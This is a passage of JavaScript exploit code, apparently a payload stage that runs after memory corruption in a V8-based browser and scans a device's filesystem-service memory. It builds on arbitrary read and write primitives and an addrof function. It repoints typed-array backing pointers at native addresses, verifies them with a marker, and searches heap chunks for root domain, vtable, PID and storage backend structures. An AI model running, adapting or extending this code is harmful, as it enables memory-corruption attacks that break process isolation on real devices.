            !isWordEqual(bytes, offset + 0x28, 0x4000, 0) ||
            !isWordEqual(bytes, offset + 0x50, 0x5A0, 0) ||
            u32Low(bytes, offset + 0x58) !== 10) {
            return true;
        }

        return !isWordEqual(bytes, offset + 0x60, 14, 0);
    }

    function hasInvalidNativeRetainedArrayHeader(buffer, offset) {
        return read64(buffer + BigInt(offset)) !== retainedHeader0 ||
            read64(buffer + BigInt(offset + 8)) !== retainedHeader1 ||
            Number(read8(buffer + BigInt(offset + 0x10))) !== 0 ||
            read64(buffer + BigInt(offset + 0x18)) !== 0n ||
            read64(buffer + BigInt(offset + 0x20)) !== 0n ||
            read64(buffer + BigInt(offset + 0x28)) !== 0n;
    }

    function hasInvalidNativeRetainedOwnerHeader(buffer, ownerOffset) {
        return read64(buffer + BigInt(ownerOffset + 0x20)) !==
                BigInt(addressPlan.storageSize) ||
            read64(buffer + BigInt(ownerOffset + 0x28)) !== 0x4000n ||
            read64(buffer + BigInt(ownerOffset + 0x50)) !== 0x5A0n ||
            Number(read32(buffer + BigInt(ownerOffset + 0x58))) !== 10 ||
            read64(buffer + BigInt(ownerOffset + 0x60)) !== 14n;
    }
}

// ----- Heap-pointer link scanning -----

/**
 * Collect the heap words that point near the seed and sit in front of a zero tail.
 * The caller merges the links it gets back with its own dedupe set.
 */
export function scanNativeLinkBuffer(input) {
    const config = input.config;
    const buffer = input.buffer;
    const bufferOffset = input.bufferOffset;
    const length = input.length;
    const sourceAddress = input.sourceAddress;
    const seed = input.seed;
    const links = input.links.slice();
    const seen = {...input.seen};
    var firstOffset = (config.CONTROL_SIZE - sourceAddress % config.CONTROL_SIZE) %
        config.CONTROL_SIZE;
    for (var offset = firstOffset; offset + 64 <= length;
        offset += config.CONTROL_SIZE) {
        var valueBig = read64(buffer + BigInt(bufferOffset + offset));

        if (valueBig <= 0x100000000n || valueBig >= 0x8000000000n ||
            valueBig % BigInt(config.CONTROL_SIZE) !== 0n) {
            continue;
        }

        var value = Number(valueBig);

        if (!Number.isSafeInteger(value) || Math.abs(value - seed) >= 0x2000000) {
            continue;
        }

        var zeroTail = true;
        for (var tail = 8; tail < 64; tail += 8) {
            if (read64(buffer + BigInt(bufferOffset + offset + tail)) !== 0n) {
                zeroTail = false;
                break;
            }
        }
        var source = sourceAddress + offset;
        var key = source.toString(16) + ":" + value.toString(16);

        if (seen[key]) {
            continue;
        }

        seen[key] = true;
        links.push({source: source, value: value, zeroTail: zeroTail});
    }
    return {links, seen};
}

// ----- Root domain table scanning -----

/** Scan one captured chunk for domain-wrapper candidates, eight bytes at a time. */
export function scanRootDomainChunk(input) {
    const config = input.config;
    const buffer = input.buffer;
    const chunkAddress = input.chunkAddress;
    const carry = input.carry;
    const candidates = input.candidates.slice();
    const seen = {...input.seen};
    for (var offset = 0; offset + 0x20 <= config.ROOT_CAPTURE_CHUNK;
        offset += 8) {
        var candidateAddress = chunkAddress + offset;
        var candidateFirst = read64(buffer + BigInt(offset));
        var candidateSecond = read64(buffer + BigInt(offset + 8));
        var candidateManager = read64(buffer + BigInt(offset + 0x18));
        var candidate = recordRootDomainCandidate(candidateAddress,
                                                  candidateFirst, candidateSecond, candidateManager);

        if (candidate) {
            var key = candidate.address.toString(16) + ":" +
                candidate.rootVptr.toString(16) + ":" +
                candidate.manager.toString(16);

            if (!seen[key]) {
                seen[key] = true;
                candidates.push(candidate);
            }
        }
    }

    if (carry && carry.bytes.length === 0x18) {
        var boundary = carry.bytes.slice();
        for (var byteIndex = 0; byteIndex < 0x18; byteIndex++) {
            boundary.push(Number(read8(buffer + BigInt(byteIndex))));
        }
        for (var boundaryOffset = 0; boundaryOffset < 0x18;
            boundaryOffset += 8) {
            var boundaryAddress = carry.address + boundaryOffset;
            var boundaryFirst = AnalysisBytes.readU64LE(boundary, boundaryOffset);
            var boundarySecond = AnalysisBytes.readU64LE(boundary,
                                                         boundaryOffset + 8);
            var boundaryManager = AnalysisBytes.readU64LE(boundary,
                                                          boundaryOffset + 0x18);
            var boundaryCandidate = recordRootDomainCandidate(boundaryAddress,
                                                              boundaryFirst, boundarySecond, boundaryManager);

            if (boundaryCandidate) {
                var boundaryKey = boundaryCandidate.address.toString(16) + ":" +
                    boundaryCandidate.rootVptr.toString(16) + ":" +
                    boundaryCandidate.manager.toString(16);

                if (!seen[boundaryKey]) {
                    seen[boundaryKey] = true;
                    candidates.push(boundaryCandidate);
                }
            }
        }
    }

    return {candidates, seen};
}


/**
 * The same pass, filtered. The retained owner layout folds into the wrapper scan
 * because owner starts are a subset of the wrapper range, and walking the chunk
 * twice for both shapes would double the read cost of the capture.
 */
export function scanRootDomainChunkPrefiltered(input) {
    const config = input.config;
    const buffer = input.buffer;
    const chunkAddress = input.chunkAddress;
    const carry = input.carry;
    const candidates = input.candidates.slice();
    const seen = {...input.seen};
    const chunkLength = config.ROOT_CAPTURE_CHUNK;
    /*
     * The owner check reads the word at +0x20 and the domain filter reads the word at
     * +0x00. Four iterations apart, the first read is the second: a four-slot ring
     * keeps the last four owner words so every qword is read once instead of twice.
     * The reuse holds only where the owner bound allowed that read, hence the two
     * edges. Below +0x20 no owner word exists yet; past chunkLength - 0x58 the +0x20
     * read fell out of the chunk and never happened, so the slot was left stale.
     */
    const ringStart = 0x20;
    const ringEnd = chunkLength - 0x58;
    var ring = [0n, 0n, 0n, 0n];
    var reads = 0;
    var offsetAddress = 0n;

    for (var offset = 0; offset + 0x20 <= chunkLength;
        offset += 8, offsetAddress += 8n) {
        var candidateAddress = chunkAddress + offset;
        var candidatePointer = buffer + offsetAddress;
        var ringSlot = (offset >>> 3) & 3;
        var candidateFirst;

        if (offset >= ringStart && offset <= ringEnd) {
            candidateFirst = ring[ringSlot];
        } else {
            candidateFirst = read64(candidatePointer);
            reads++;
        }

        /*
         * The owner layout guards more strictly than a plain domain wrapper, so its
         * scan folds into this aligned pass instead of walking every word twice.
         * Owner starts are a subset of the wrapper scan range.
         */
        if (offset + 0x78 <= chunkLength) {
            var ownerWord = read64(candidatePointer + 0x20n);
            reads++;
            ring[ringSlot] = ownerWord;

            if (isRetainedOwnerAtPointer(candidatePointer, input, ownerWord)) {
                input.rememberRetainedOwner(candidateAddress,
                                            input.copyNativeBytes(candidatePointer, 0x78), 0);
            }
        }

        var candidateSecond = undefined; // Fresh value for this slot.

        /*
         * A domain candidate needs a canonical first word. The second word is only
         * fetched when that condition holds or when a cache-array header matches,
         * so both searches still run to completion.
         */
        if (input.scanRetainedArrays && offset + 0x5A0 <=
                config.ROOT_CAPTURE_CHUNK &&
            candidateFirst === input.retainedHeader0) {
            candidateSecond = read64(candidatePointer + 8n);

            if (isRetainedArrayAtPointer(candidateSecond, candidatePointer,
                                         input)) {
                input.rememberRetainedArray(candidateAddress,
                                            input.copyNativeBytes(candidatePointer, 0x5A0), 0);
            }
        }

        if (candidateFirst < 0x28E0n ||
            !RootLayout.isCanonicalPointer(candidateFirst)) {
            continue;
        }

        if (candidateSecond === undefined) {
            candidateSecond = read64(candidatePointer + 8n);
        }

        if (candidateSecond - candidateFirst !== 0x58n) {
            continue;
        }

        var vptrPairRoot = candidateFirst - 0x28E0n;

        if (!RootLayout.isCanonicalPointer(candidateSecond) ||
            !RootLayout.isCanonicalPointer(vptrPairRoot) ||
            vptrPairRoot + 0x5880n >= 0x8000000000n) {
            continue;
        }

        var candidateManager = read64(candidatePointer + 0x18n);
        var candidate = recordRootDomainCandidate(candidateAddress,
                                                  candidateFirst, candidateSecond, candidateManager);

        if (candidate) {
            var key = candidate.address.toString(16) + ":" +
                candidate.rootVptr.toString(16) + ":" +
                candidate.manager.toString(16);

            if (!seen[key]) {
                seen[key] = true;
                candidates.push(candidate);
            }
        }
    }

    if (carry && carry.bytes.length === 0x18) {
        var boundary = carry.bytes.concat(input.copyNativeBytes(buffer, 0x18));
        for (var boundaryOffset = 0; boundaryOffset < 0x18;
            boundaryOffset += 8) {
            var boundaryAddress = carry.address + boundaryOffset;
            var boundaryFirst = AnalysisBytes.readU64LE(boundary, boundaryOffset);
            var boundarySecond = AnalysisBytes.readU64LE(boundary,
                                                         boundaryOffset + 8);

            if (boundarySecond - boundaryFirst !== 0x58n ||
                boundaryFirst < 0x28E0n) {
                continue;
            }

            var boundaryRootVptr = boundaryFirst - 0x28E0n;

            if (!RootLayout.isCanonicalPointer(boundaryFirst) ||
                !RootLayout.isCanonicalPointer(boundarySecond) ||
                !RootLayout.isCanonicalPointer(boundaryRootVptr) ||
                boundaryRootVptr + 0x5880n >= 0x8000000000n) {
                continue;
            }

            var boundaryManager = AnalysisBytes.readU64LE(boundary,
                                                          boundaryOffset + 0x18);
            var boundaryCandidate = recordRootDomainCandidate(boundaryAddress,
                                                              boundaryFirst, boundarySecond, boundaryManager);

            if (boundaryCandidate) {
                var boundaryKey = boundaryCandidate.address.toString(16) + ":" +
                    boundaryCandidate.rootVptr.toString(16) + ":" +
                    boundaryCandidate.manager.toString(16);

                if (!seen[boundaryKey]) {
                    seen[boundaryKey] = true;
                    candidates.push(boundaryCandidate);
                }
            }
        }
    }

    return {candidates, seen, reads};
}

/**
 * The same pass, reading the chunk through a `Uint32Array` the payload owns.
 *
 * `read64` pays a full victim-array round trip per qword (1.46 us measured) and the
 * pass reads one per offset; indexing a view over the same bytes costs 0.17 us and
 * touches no primitive at all (PLAT-10). Every decision below is the decision the
 * read64 pass makes: the hot comparisons run on 32 bits, and as soon as a word
 * matches the plan header, an owner size or the canonical shape, the code rebuilds
 * the BigInt and hands it to the same helper the native pass uses.
 *
 * `input.words` must cover the chunk. Callers get one from `openChunkView`, which
 * returns null when the core exposes no `addrof`.
 */
export function scanRootDomainChunkFromView(input) {
    const config = input.config;
    const buffer = input.buffer;
    const chunkAddress = input.chunkAddress;
    const carry = input.carry;
    const candidates = input.candidates.slice();
    const seen = {...input.seen};
    const chunkLength = config.ROOT_CAPTURE_CHUNK;
    const words = input.words;
    /*
     * The constants compared against, split once, so the hot path never builds a
     * BigInt. Comparing the halves is the same test as comparing the values.
     */
    const header0Low = Number(input.retainedHeader0 & 0xFFFFFFFFn);
    const header0High = Number((input.retainedHeader0 >> 32n) & 0xFFFFFFFFn);
    const ownerSizeLow = Number(input.retainedOwnerSize & 0xFFFFFFFFn);
    const ownerSizeHigh = Number((input.retainedOwnerSize >> 32n) & 0xFFFFFFFFn);
    var reads = 0;

    for (var offset = 0; offset + 0x20 <= chunkLength; offset += 8) {
        var wordIndex = offset >>> 2;
        var firstHigh = words[wordIndex + 1];
        var candidateAddress = chunkAddress + offset;

        /*
         * The native pass folds the owner scan into this one and keeps a four-slot
         * ring so the word at +0x20 is not read twice. Indexing makes the reuse free,
         * so this pass keeps no ring and reads each qword exactly once.
         */
        if (offset + 0x78 <= chunkLength) {
            var ownerIndex = (offset + 0x20) >>> 2;

            if (words[ownerIndex] === ownerSizeLow && words[ownerIndex + 1] === ownerSizeHigh) {
                var ownerPointer = buffer + BigInt(offset);
                var ownerWord = (BigInt(words[ownerIndex + 1]) << 32n) | BigInt(words[ownerIndex]);

                if (isRetainedOwnerAtPointer(ownerPointer, input, ownerWord)) {
                    input.rememberRetainedOwner(candidateAddress,
                                                input.copyNativeBytes(ownerPointer, 0x78), 0);
                }
            }
        }

        /*
         * Nine words out of ten fail both shapes on their high half alone, so the low half
         * is only read once the high half leaves a chance. This is the same decision as
         * testing both halves: a header needs its exact high half, and a canonical pointer
         * needs a high half in [1, 0x7F].
         */
        if (firstHigh !== header0High && (firstHigh < 1 || firstHigh > 0x7F)) {
            continue;
        }

        var firstLow = words[wordIndex];
        var headerMatch = input.scanRetainedArrays && offset + 0x5A0 <= chunkLength &&
            firstLow === header0Low && firstHigh === header0High;
        /*
         * isCanonicalPointer, decided on 32 bits: 0x100000000 <= value < 0x8000000000
         * and a multiple of 8. A value with a non-zero high word already exceeds
         * 0x28E0, so the small-value test of the native pass is implied here.
         */
        var canonical = firstHigh >= 1 && firstHigh <= 0x7F && (firstLow & 7) === 0;

        if (!headerMatch && !canonical) {
            continue;
        }

        /*
         * The domain shape needs `second - first == 0x58`, and about 1 881 words per
         * chunk look canonical in a heap full of pointers. Testing the delta on the
         * view rejects them for two array reads instead of a read64 plus two BigInt
         * constructions, which is what made this pass cost 19 ms per chunk.
         */
        var nextLow = words[wordIndex + 2];
        var nextHigh = words[wordIndex + 3];
        var shiftedLow = firstLow + 0x58;
        var shiftCarry = shiftedLow > 0xFFFFFFFF ? 1 : 0;
        var deltaMatches = nextLow === (shiftedLow >>> 0) && nextHigh === firstHigh + shiftCarry;

        if (!headerMatch && !deltaMatches) {
            continue;
        }

        var candidatePointer = buffer + BigInt(offset);
        var candidateFirst = (BigInt(firstHigh) << 32n) | BigInt(firstLow);
        /* Explicit reset: `var` is function-scoped, so this survives the iteration. */
        var candidateSecond = undefined;

        if (headerMatch) {
            candidateSecond = read64(candidatePointer + 8n);
            reads++;

            if (isRetainedArrayAtPointer(candidateSecond, candidatePointer, input)) {
                input.rememberRetainedArray(candidateAddress,
                                            input.copyNativeBytes(candidatePointer, 0x5A0), 0);
            }
        }

        if (!canonical) {
            continue;
        }

        if (candidateSecond === undefined) {
            candidateSecond = (BigInt(nextHigh) << 32n) | BigInt(nextLow);
        }

        if (candidateSecond - candidateFirst !== 0x58n) {
            continue;
        }

        var vptrPairRoot = candidateFirst - 0x28E0n;

        if (!RootLayout.isCanonicalPointer(candidateSecond) ||
            !RootLayout.isCanonicalPointer(vptrPairRoot) ||
            vptrPairRoot + 0x5880n >= 0x8000000000n) {
            continue;
        }

        var candidateManager = read64(candidatePointer + 0x18n);
        reads++;

        var candidate = recordRootDomainCandidate(candidateAddress, candidateFirst,
                                                  candidateSecond, candidateManager);

        if (candidate) {
            var key = candidate.address.toString(16) + ":" +
                candidate.rootVptr.toString(16) + ":" +
                candidate.manager.toString(16);

            if (!seen[key]) {
                seen[key] = true;
                candidates.push(candidate);
            }
        }
    }

    if (carry && carry.bytes.length === 0x18) {
        var boundary = carry.bytes.concat(input.copyNativeBytes(buffer, 0x18));
        for (var boundaryOffset = 0; boundaryOffset < 0x18;
            boundaryOffset += 8) {
            var boundaryAddress = carry.address + boundaryOffset;
            var boundaryFirst = AnalysisBytes.readU64LE(boundary, boundaryOffset);
            var boundarySecond = AnalysisBytes.readU64LE(boundary,
                                                         boundaryOffset + 8);

            if (boundarySecond - boundaryFirst !== 0x58n ||
                boundaryFirst < 0x28E0n) {
                continue;
            }

            var boundaryRootVptr = boundaryFirst - 0x28E0n;

            if (!RootLayout.isCanonicalPointer(boundaryFirst) ||
                !RootLayout.isCanonicalPointer(boundarySecond) ||
                !RootLayout.isCanonicalPointer(boundaryRootVptr) ||
                boundaryRootVptr + 0x5880n >= 0x8000000000n) {
                continue;
            }

            var boundaryManager = AnalysisBytes.readU64LE(boundary,
                                                          boundaryOffset + 0x18);
            var boundaryCandidate = recordRootDomainCandidate(boundaryAddress,
                                                              boundaryFirst, boundarySecond, boundaryManager);

            if (boundaryCandidate) {
                var boundaryKey = boundaryCandidate.address.toString(16) + ":" +
                    boundaryCandidate.rootVptr.toString(16) + ":" +
                    boundaryCandidate.manager.toString(16);

                if (!seen[boundaryKey]) {
                    seen[boundaryKey] = true;
                    candidates.push(boundaryCandidate);
                }
            }
        }
    }

    return {candidates, seen, reads};
}

/*
 * Marker written into the buffer before the view is trusted. The next IStorage::Read
 * overwrites the first chunk, so it leaves no trace behind.
 */
const CHUNK_VIEW_MARKER = 0x0F1E2D3C4B5A6978n;
const CHUNK_VIEW_MARKER_LOW = 0x4B5A6978;
const CHUNK_VIEW_MARKER_HIGH = 0x0F1E2D3C;

/**
 * The 32-bit halves of a little-endian qword inside a byte array.
 *
 * `>>> 0` normalises the sign bit that `<< 24` introduces, so both halves compare as
 * unsigned values against constants written the same way.
 */
export function u32Low(bytes, offset) {
    return (bytes[offset] | (bytes[offset + 1] << 8) |
        (bytes[offset + 2] << 16) | (bytes[offset + 3] << 24)) >>> 0;
}

export function isWordEqual(bytes, offset, low, high) {
    return u32Low(bytes, offset) === low && u32Low(bytes, offset + 4) === high;
}

export function isZeroWord(bytes, offset) {
    return isWordEqual(bytes, offset, 0, 0);
}

/** Copy one region of a byte view into the plain array the record predicates read. */
export function toByteArray(bytes, start, length) {
    var out = new Array(length);

    for (var i = 0; i < length; i++) {
        out[i] = bytes[start + i];
    }

    return out;
}

/**
 * Put one view's own buffer back.
 *
 * The external pointer and the base pointer are per view, not per buffer: a second
 * `Uint8Array` over the same `ArrayBuffer` keeps its own pair, which is why both views
 * are repointed and both are restored.
 */
function writeViewPointer(object, external, base) {
    if (!object) {
        return;
    }

    write64(object + 0x28n, external);
    write64(object + 0x30n, base);
}

/**
 * Point a pair of views at a native buffer, or give up and leave native memory alone.
 *
 * The word view serves the scan pass, the byte view serves the boundary pass. Each keeps
 * its own external pointer, so each is repointed. The self-test then proves both follow
 * the marker before the caller trusts them: a view that silently kept its own buffer
 * would hand back zeros, and a scan over zeros finds nothing without failing.
 */
function openChunkView(address, length) {
    if (typeof addrof !== "function") {
        return null;
    }

    var view = {words: new Uint32Array(length >>> 2), bytes: new Uint8Array(length),
        wordsObject: null, bytesObject: null,
        savedWordsExternal: 0n, savedWordsBase: 0n,
        savedBytesExternal: 0n, savedBytesBase: 0n};

    try {
        var wordsObject = addrof(view.words);
        var wordsExternal = read64(wordsObject + 0x28n);
        var wordsBase = read64(wordsObject + 0x30n);
        var bytesObject = addrof(view.bytes);
        var bytesExternal = read64(bytesObject + 0x28n);
        var bytesBase = read64(bytesObject + 0x30n);

        /*
         * `+0x28` is the external pointer and `+0x30` the base pointer. A plain view has
         * a zero base pointer, so the external pointer alone is the data address
         * (PLAT-11: reading the two as one 64-bit word is what makes the loader's own
         * `get_backing_store` land 0x23b4_0000_0000 above the buffer).
         */
        writeViewPointer(wordsObject, address, 0n);
        view.wordsObject = wordsObject;
        view.savedWordsExternal = wordsExternal;
        view.savedWordsBase = wordsBase;

        writeViewPointer(bytesObject, address, 0n);
        view.bytesObject = bytesObject;
        view.savedBytesExternal = bytesExternal;
        view.savedBytesBase = bytesBase;
    } catch {
        closeChunkView(view);

        return null;
    }

    var marked = false;

    try {
        write64(address, CHUNK_VIEW_MARKER);
        marked = view.words[0] === CHUNK_VIEW_MARKER_LOW &&
            view.words[1] === CHUNK_VIEW_MARKER_HIGH &&
            u32Low(view.bytes, 0) === CHUNK_VIEW_MARKER_LOW &&
            u32Low(view.bytes, 4) === CHUNK_VIEW_MARKER_HIGH;
    } catch {
        marked = false;
    }

    if (!marked) {
        closeChunkView(view);

        return null;
    }

    return view;
}

/**
 * Give both arrays back their own buffers.
 *
 * Leaving a pointer in place would make V8 free a buffer the payload does not own
 * once the array is collected, so this runs on every exit of the capture loop.
 */
function closeChunkView(view) {
    if (!view) {
        return;
    }

    writeViewPointer(view.wordsObject, view.savedWordsExternal, view.savedWordsBase);
    writeViewPointer(view.bytesObject, view.savedBytesExternal, view.savedBytesBase);
}

/** Copy the last 0x18 bytes of a capture chunk, which carry the domain tail. */
export function captureDomainTail(input) {
    const config = input.config;
    const buffer = input.buffer;
    const chunkAddress = input.chunkAddress;
    var bytes = input.copyNativeBytes(buffer + BigInt(config.ROOT_CAPTURE_CHUNK - 0x18), 0x18);
    return {address: chunkAddress + config.ROOT_CAPTURE_CHUNK - 0x18,
        bytes: bytes};
}

/** Build one domain candidate and drop it when its root vptr falls outside user space. */
export function recordRootDomainCandidate(address, first, second, manager) {
    var candidate = RootLayout.makeDomainCandidate(address, first, second,
                                                   manager, {domainVptrDelta: 0x58n, rootVptrDelta: 0x28E0n});

    if (!candidate || BigInt(candidate.rootVptr) + 0x5880n >= 0x8000000000n) {
        return null;
    }

    return candidate;
}

// ----- Root backend inspection -----

/*
 * The reference fs-root-pid implementation follows each root pointer and checks
 * raw == control + 0x18, a canonical backend vptr, and PID == root PID or 1. It has
 * no firmware-specific NCA or save vtable constant, so this guard records the vptr
 * shape and never claims a concrete class identity.
 */
export async function inspectRootBackend(name, raw, control, pidOffset, rootPid,
                                         outputBuf, input) {
    var expectedPidOffset = -1;

    if (name === "nca") {
        expectedPidOffset = 0x20;
    } else if (name === "save") {
        expectedPidOffset = 0x28;
    }

    var linksOk = expectedPidOffset === pidOffset &&
        RootLayout.isCanonicalPointer(raw) && RootLayout.isCanonicalPointer(control) &&
        raw === control + 0x18n;

    if (!linksOk) {
        return {name: name, read: false, linksOk: false,
            vptrShapeOk: false, pidOk: false, stable: false};
    }

    var backendAddress = Number(raw);
    var backendRead = await readFsAddressBytes({...input,
        address: backendAddress, length: 0x60, outputBuf});

    if (!backendRead.ok) {
        return {name: name, read: false, linksOk: true,
            vptrShapeOk: false, pidOk: false, stable: false};
    }

    var vptr = AnalysisBytes.readU64LE(backendRead.bytes, 0);
    var vptrShapeOk = RootLayout.isCanonicalPointer(vptr);

    if (!vptrShapeOk) {
        return {name: name, read: true, linksOk: true,
            vptrShapeOk: false, pidOk: false, stable: false};
    }

    var pid = AnalysisBytes.readU64LE(backendRead.bytes, pidOffset);
    var pidPlausible = pid > 0n && pid < 0x1000000n;
    var pidMatchesRootOrOne = pid === rootPid || pid === 1n;
    var pidOk = pidPlausible && pidMatchesRootOrOne;
    var reread = await readFsAddressBytes({...input,
        address: backendAddress, length: 0x60, outputBuf});
    var stable = reread.ok && AnalysisBytes.equal(reread.bytes,
                                                  backendRead.bytes);
    return {name: name, address: backendAddress, read: true,
        linksOk: linksOk, vptrShapeOk: vptrShapeOk, pidOk: pidOk,
        stable: stable, vptr: vptr, pid: pid,
        bytes: backendRead.bytes.slice()};
}

/* The caller guards the chunk bound, so the word at +0x20 arrives already read. */
function isRetainedOwnerAtPointer(candidatePointer, input, ownerWord) {
    return ownerWord === input.retainedOwnerSize &&
        read64(candidatePointer + 0x28n) === 0x4000n &&
        read64(candidatePointer + 0x50n) === 0x5A0n &&
        Number(read32(candidatePointer + 0x58n)) === 10 &&
        read64(candidatePointer + 0x60n) === 14n;
}

function isRetainedArrayAtPointer(candidateSecond, candidatePointer, input) {
    return candidateSecond === input.retainedHeader1 &&
        Number(read8(candidatePointer + 0x10n)) === 0 &&
        read64(candidatePointer + 0x18n) === 0n &&
        read64(candidatePointer + 0x20n) === 0n &&
        read64(candidatePointer + 0x28n) === 0n;
}
